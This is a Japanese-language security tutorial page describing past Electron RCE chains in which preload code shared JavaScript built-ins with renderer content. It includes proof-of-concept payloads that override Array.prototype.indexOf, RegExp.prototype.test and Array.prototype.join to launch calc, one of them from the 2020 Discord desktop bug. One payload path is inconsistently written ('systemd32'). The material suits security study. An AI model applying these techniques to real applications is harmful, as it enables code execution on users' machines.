# <span class="translation-source-anchor" id="electron-contextisolation-rce-via-preload-code"></span>ElectronのcontextIsolationにおけるpreloadコード経由のRCE

{{#include ../../banners/hacktricks-training.md}}

これらは、preloadコードがJavaScriptの組み込み機能や特権APIを、攻撃者が制御するrendererコンテンツと共有していた**過去の攻撃チェーン**です。context isolationが有効な場合、preloadとページは通常、別々のJavaScriptレルムを持つため、ページでのプロトタイプの上書きがpreloadのオブジェクトに自動的に影響することはありません。正確なElectron／アプリケーションのバージョンとブリッジの実装に照らして、攻撃チェーンを検証してください。<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="example-1"></span>例1

[https://speakerdeck.com/masatokinugawa/electron-abusing-the-lack-of-context-isolation-curecon-en?slide=30](https://speakerdeck.com/masatokinugawa/electron-abusing-the-lack-of-context-isolation-curecon-en?slide=30)<sup>[[1]](#references)</sup>からの例

このコードは、http(s)リンクを既定のブラウザーで開きます。

![ElectronのcontextIsolationにおけるpreloadコード経由のRCE - 例1：このコードはhttp(s)リンクを既定のブラウザーで開きます](<../../images/image (768).png>)

影響を受けた過去のアプリケーションでは、`file:///C:/Windows/System32/calc.exe`のようなローカルファイルへのナビゲーションがOSの起動処理に到達する可能性がありました。`SAFE_PROTOCOLS.indexOf`はそれを防ぐ目的で使われていました。

そのため、攻撃者はXSSまたは任意のページへのナビゲーションを介して、次のJSコードを注入できました。

```html
<script>
  Array.prototype.indexOf = function () {
    return 1337
  }
</script>
```

`SAFE_PROTOCOLS.indexOf`の呼び出しは常に1337を返すため、攻撃者は保護を回避してcalcを実行できます。最終的なエクスプロイト：

```html
<script>
  Array.prototype.indexOf = function () {
    return 1337
  }
</script>
<a href="file:///C:/Windows/systemd32/calc.exe">CLICK</a>
```

許可を求めるプロンプトを表示させずにプログラムを実行する別の方法については、元のスライドを確認してください。<sup>[[1]](#references)</sup>

過去のDiscordの攻撃チェーンでは、UNC形式の`file://127.0.0.1/electron/rce.jar`を読み込む方法も、別の潜在的な実行経路として検討されていました。正確なWindows／Electronビルドで到達可能か検証してください。<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="example-2-discord-app-rce"></span>例2：DiscordアプリのRCE

[https://mksben.l0.cm/2020/10/discord-desktop-rce.html?m=1](https://mksben.l0.cm/2020/10/discord-desktop-rce.html?m=1)<sup>[[2]](#references)</sup>からの例

preloadスクリプトを調べたところ、Discordが、一部の許可されたモジュールを`DiscordNative.nativeModules.requireModule('MODULE-NAME')`経由で呼び出せる関数を、ウェブページに公開していることがわかりました。\
ここでは、_child_process_ モジュールのようにRCEに直接利用できるモジュールは使えませんでしたが、**JavaScriptの組み込みメソッドを上書きし、公開されたモジュールの実行に干渉することでRCEを実現できるコードを見つけました**。

以下はPoCです。devToolsから「_discord_utils_」というモジュールで定義された`getGPUDriverVersions`関数を**呼び出すと**、**calc**アプリケーションが**起動する**ことを確認できました。その際、**`RegExp.prototype.test`と`Array.prototype.join`を上書きしています**。

```javascript
RegExp.prototype.test = function () {
  return false
}
Array.prototype.join = function () {
  return "calc"
}
DiscordNative.nativeModules
  .requireModule("discord_utils")
  .getGPUDriverVersions()
```

`getGPUDriverVersions`関数は、次のように「_execa_」ライブラリを使ってプログラムを実行しようとします。

```javascript
module.exports.getGPUDriverVersions = async () => {
  if (process.platform !== "win32") {
    return {}
  }

  const result = {}
  const nvidiaSmiPath = `${process.env["ProgramW6432"]}/NVIDIA Corporation/NVSMI/nvidia-smi.exe`

  try {
    result.nvidia = parseNvidiaSmiOutput(await execa(nvidiaSmiPath, []))
  } catch (e) {
    result.nvidia = { error: e.toString() }
  }

  return result
}
```

通常、_execa_ は`nvidiaSmiPath`変数で指定された「_nvidia-smi.exe_」を実行しようとします。しかし、`RegExp.prototype.test`と`Array.prototype.join`が上書きされているため、**引数は「**_**calc**_**」に置き換えられます（_execa**_**の内部処理で**）。

具体的には、過去の`cross-spawn`パーサーにおけるコマンド解決と引数処理の経路に影響を与えることで、引数が置き換えられます。<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [Electron：context isolationの欠如を悪用する - CureCon（英語）](https://speakerdeck.com/masatokinugawa/electron-abusing-the-lack-of-context-isolation-curecon-en?slide=30)
- [2] [DiscordデスクトップアプリのRCE](https://mksben.l0.cm/2020/10/discord-desktop-rce.html?m=1)
- [3] [Electron — コンテキスト分離](https://www.electronjs.org/docs/latest/tutorial/context-isolation)
- [4] [`node-cross-spawn`のパーサー改訂とチェーンで使用される正確なパス（36～55行）](https://github.com/moxystudio/node-cross-spawn/blob/16feb534e818668594fd530b113a028c0c06bddc/lib/parse.js#L36-L55)

{{#include ../../banners/hacktricks-training.md}}
